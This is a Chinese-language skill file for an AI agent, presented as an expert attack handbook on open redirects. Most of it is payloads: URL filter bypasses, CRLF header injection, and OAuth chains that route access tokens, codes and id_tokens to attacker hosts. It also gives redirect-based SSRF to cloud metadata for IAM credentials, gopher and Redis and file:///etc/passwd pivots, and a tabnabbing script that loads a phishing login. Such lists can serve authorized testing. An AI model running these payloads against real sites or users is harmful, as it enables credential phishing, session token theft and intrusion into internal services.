---
name: open-redirect
description: >-
  开放重定向手册。当 URL 参数、表单 action 或 JavaScript 汇聚点控制导航目标，并可能将用户重定向到攻击者控制的目的地时使用。
---

# SKILL: 开放重定向 — 专家攻击手册

> **AI 加载说明**：开放重定向技术。涵盖基于参数的重定向、JavaScript 汇聚点、过滤器绕过，以及与钓鱼、CSRF Referer 绕过、OAuth 令牌窃取和 SSRF 的链式利用。常被低估，但对钓鱼以及作为多步利用链的构建模块至关重要。

## 1. 核心概念

当应用程序将用户重定向到由用户输入派生且未经校验的 URL 时，就会发生开放重定向。受信任的域充当钓鱼或令牌窃取的“跳板”。

```
https://trusted.com/redirect?url=https://evil.com
→ User sees trusted.com in the link → clicks → lands on evil.com
```

---

## 2. 查找重定向参数

### 常见参数名

```text
?url=           ?redirect=      ?next=          ?dest=
?destination=   ?redir=         ?return=        ?returnUrl=
?go=            ?forward=       ?target=        ?out=
?continue=      ?link=          ?view=          ?to=
?ref=           ?callback=      ?path=          ?rurl=
```

### 服务端汇聚点

```
HTTP 301/302 Location header
PHP: header("Location: $input")
Python: redirect(input)
Java: response.sendRedirect(input)
Node: res.redirect(input)
```

### 客户端（JavaScript）汇聚点

```javascript
window.location = input
window.location.href = input
window.location.replace(input)
window.open(input)
document.location = input
```

---

## 3. 过滤器绕过技术

| 校验方式 | 绕过 |
|---|---|
| 检查 URL 是否以 `/` 开头 | `//evil.com`（协议相对） |
| 检查域是否包含 `trusted.com` | `evil.com?trusted.com` 或 `trusted.com.evil.com` |
| 阻止 `http://` | `//evil.com`、`https://evil.com`、`\/\/evil.com` |
| 检查 URL 是否以 `https://trusted.com` 开头 | `https://trusted.com@evil.com`（userinfo） |
| 正则 `^/[^/]`（仅相对路径） | `/\evil.com`（某些浏览器将反斜杠视为路径分隔符） |
| Django `endswith('target.com')` | `http://evil.com/www.target.com` — URL 路径以目标域结尾 |
| 按域后缀白名单 | `*.trusted.com` 上的子域接管 |

```text
# Protocol-relative:
//evil.com

# Userinfo bypass:
https://trusted.com@evil.com

# Backslash trick:
/\evil.com
/\/evil.com

# URL encoding:
https://trusted.com/%2F%2Fevil.com

# Django endswith bypass:
http://evil.com/www.target.com
http://evil.com?target.com

# Trusted site double-redirect (e.g., via Baidu link service):
https://link.target.com/?url=http://evil.com

# Special character confusion:
http://evil.com#@trusted.com        # fragment as authority
http://evil.com?trusted.com         # query string confusion
http://trusted.com%00@evil.com      # null byte truncation

# Tab/newline in URL (browser ignores whitespace):
java%09script:alert(1)
```

---

## 4. 利用链

### 钓鱼放大

攻击者发送：`https://bigbank.com/redirect?url=https://bigbank-login.evil.com`
受害者看到 `bigbank.com` → 点击 → 在克隆站点输入凭据。

### OAuth 令牌窃取

如果 OAuth `redirect_uri` 允许在授权域上进行开放重定向：
```
/authorize?redirect_uri=https://trusted.com/redirect?url=https://evil.com
→ Authorization code or token appended to evil.com URL
→ Attacker captures token from URL fragment or query
```

### CSRF Referer 绕过

某些 CSRF 防护会检查 `Referer` 头是否包含受信任域：
```
1. Attacker page links to: https://trusted.com/redirect?url=https://trusted.com/change-email
2. Redirect preserves Referer from trusted.com
3. CSRF protection passes because Referer = trusted.com
```

### 通过重定向实现 SSRF

当服务端跟随重定向时：
```
?url=https://attacker.com/redirect-to-internal
# attacker.com returns 302 → http://169.254.169.254/
# Server follows redirect → SSRF to metadata endpoint
```

---

## 5. 测试检查清单

```
□ Identify all URL parameters that trigger redirects
□ Test external domain: ?url=https://evil.com
□ Test protocol-relative: ?url=//evil.com
□ Test userinfo bypass: ?url=https://trusted.com@evil.com
□ Test backslash: ?url=/\evil.com
□ Test JavaScript sink: ?url=javascript:alert(1) (DOM-based)
□ Check OAuth flows for redirect_uri open redirect
□ Verify if redirect preserves auth tokens in URL
```

---

## 6. TABNABBING（反向 TABNABBING）

### 概念

当链接使用 `target="_blank"` 打开新标签页但**没有** `rel="noopener"` 时：

- 新页面可以访问 `window.opener`
- 它可以重定向**原始**页面：`window.opener.location = "https://phishing.com/login"`
- 用户返回“原始”标签页 → 看到伪造的登录页面 → 输入凭据

### 检测

```html
<!-- Vulnerable: -->
<a href="https://external.com" target="_blank">Click here</a>

<!-- Safe: -->
<a href="https://external.com" target="_blank" rel="noopener noreferrer">Click here</a>
```

### 利用

```javascript
// On the attacker-controlled page (opened via target="_blank"):
if (window.opener) {
    window.opener.location = "https://phishing.com/fake-login.html";
}
```

### 查找位置

- 包含链接的用户生成内容（论坛、评论、个人资料）
- 指向外部域的 `target="_blank"` 链接
- 在新标签页中打开的 PDF 查看器、文档预览

---

## 7. 开放重定向 → OAUTH 令牌窃取（详细链）

### 7.1 OAuth 隐式流程

在隐式流程中，访问令牌通过 URL 片段返回（`#access_token=...`）。如果 `redirect_uri` 允许在授权域上进行开放重定向：

```text
/authorize?response_type=token
  &client_id=CLIENT
  &redirect_uri=https://target.com/callback/../redirect?url=https://evil.com
  &scope=read

Flow:
1. User authenticates → authorization server redirects to:
   https://target.com/redirect?url=https://evil.com#access_token=SECRET
2. Open redirect fires → browser navigates to:
   https://evil.com#access_token=SECRET
3. Attacker page reads location.hash → captures access token
```

### 7.2 授权码流程

授权码作为查询参数发送。如果重定向链保留了查询参数：

```text
/authorize?response_type=code
  &client_id=CLIENT
  &redirect_uri=https://target.com/callback%2f..%2fredirect%3furl%3dhttps://evil.com

Flow:
1. Authorization server validates redirect_uri prefix → matches https://target.com/
2. Redirects to: https://target.com/redirect?url=https://evil.com&code=AUTH_CODE
3. Open redirect sends victim to: https://evil.com?code=AUTH_CODE
4. Attacker exchanges code for access token
```

### 7.3 OIDC id_token 片段泄露

```text
/authorize?response_type=id_token
  &client_id=CLIENT
  &redirect_uri=https://target.com/cb
  &nonce=NONCE

If redirect_uri points to open redirect endpoint:
→ id_token in fragment sent to attacker
→ Attacker has signed identity assertion
→ Can authenticate as victim on any RP accepting this IdP
```

### 7.4 redirect_uri 校验绕过模式

```text
redirect_uri=https://target.com/callback/../open-redirect?url=evil.com
redirect_uri=https://target.com/callback?next=https://evil.com
redirect_uri=https://target.com/callback%23@evil.com
redirect_uri=https://target.com/callback/../../redirect
redirect_uri=https://target.com/callback#@evil.com
```

---

## 8. 开放重定向 → SSRF 链

### 服务端跟随重定向

当服务端组件跟随 HTTP 重定向时（例如 URL 预览、链接展开器、webhook、图片抓取器）：

```text
1. Submit URL to server-side fetcher: http://attacker.com/redirect
2. attacker.com responds: 302 Location: http://169.254.169.254/latest/meta-data/
3. Server follows redirect → SSRF to cloud metadata endpoint
4. Response (IAM credentials) returned to attacker or visible in preview
```

### 用于绕过过滤器的多跳重定向

```text
1. Server blocks direct requests to 169.254.169.254
2. Submit: http://attacker.com/r1
3. r1 → 302 → http://attacker.com/r2  (same domain, passes filter)
4. r2 → 302 → http://169.254.169.254/ (internal, filter not re-checked)
```

### DNS rebinding 变体

```text
1. attacker.com resolves to attacker's public IP (TTL=0)
2. Server resolves attacker.com → public IP → passes SSRF filter
3. Connection established, but HTTP redirect points to attacker.com again
4. Second DNS resolution: attacker.com now resolves to 169.254.169.254
5. Server follows redirect to internal address
```

### 通过重定向协议实现作用域扩展

```text
http://attacker.com/redirect → gopher://127.0.0.1:6379/...  (Redis SSRF)
http://attacker.com/redirect → file:///etc/passwd            (local file read)
http://attacker.com/redirect → dict://127.0.0.1:11211/       (Memcached)
```

并非所有 HTTP 客户端都会跟随跨协议重定向，但 `curl`（默认）和某些库会。

---

## 9. 用于重定向绕过的 URL 解析器混淆

当重定向校验函数解析 URL 的方式与最终处理它的浏览器或服务器不同时：

### 协议相对 URL

```text
//attacker.com
→ Browser: https://attacker.com (inherits current page protocol)
→ Some validators: relative path "/attacker.com" (wrong)
```

### 反斜杠混淆

```text
\/\/attacker.com
/\/attacker.com
→ Many browsers normalize \ to / in URLs
→ Validators treating \ as path character may allow it
```

### userinfo 段滥用

```text
//attacker.com\@target.com
→ Browser: navigates to attacker.com (@ is userinfo delimiter)
→ Validator sees "target.com" in the string → passes allowlist check

//target.com@attacker.com
→ Browser: userinfo=target.com, host=attacker.com
→ Validator checks "starts with target.com" → passes

https://target.com%2F@attacker.com
→ URL-decoded: target.com/ as userinfo, host=attacker.com
```

### 双重编码

```text
//attacker%252ecom
→ First decode: //attacker%2ecom (passes validator)
→ Second decode (by server/browser): //attacker.com (actual redirect)
```

### CRLF 注入 + 重定向

```text
/%0d%0aLocation:%20https://attacker.com
→ If server reflects the path in a header context:
   HTTP/1.1 302 Found
   Location: /
   Location: https://attacker.com  ← injected header wins
```

### 片段混淆

```text
https://target.com#@attacker.com
→ Browser: host=target.com, fragment=@attacker.com
→ But some JS-based redirects: window.location = url → may process differently

https://attacker.com#.target.com
→ Validator: sees "target.com" in string → passes
→ Browser: navigates to attacker.com (fragment ignored in navigation)
```

### 特殊字符

```text
https://attacker.com%E3%80%82target.com
→ Unicode ideographic full stop (U+3002) — some parsers treat as dot
→ Browser may normalize differently than validator

https://attacker。com    (U+3002 fullwidth period)
https://attacker．com    (U+FF0E fullwidth full stop)
```

### URL 解析器差异汇总表

| Payload | 校验器看到的内容 | 浏览器导航到 |
|---------|---------------|---------------------|
| `//evil.com` | 相对路径 | `https://evil.com` |
| `\/\/evil.com` | 路径 `\/\/evil.com` | `https://evil.com` |
| `//evil.com\@target.com` | 包含 `target.com` | `https://evil.com` |
| `//target.com@evil.com` | 以 `target.com` 开头 | `https://evil.com` |
| `/%0d%0aLocation: https://evil.com` | 路径字符串 | 头注入 → 重定向 |
| `//evil%252ecom` | `evil%2ecom`（不是域） | `evil.com`（双重解码后） |
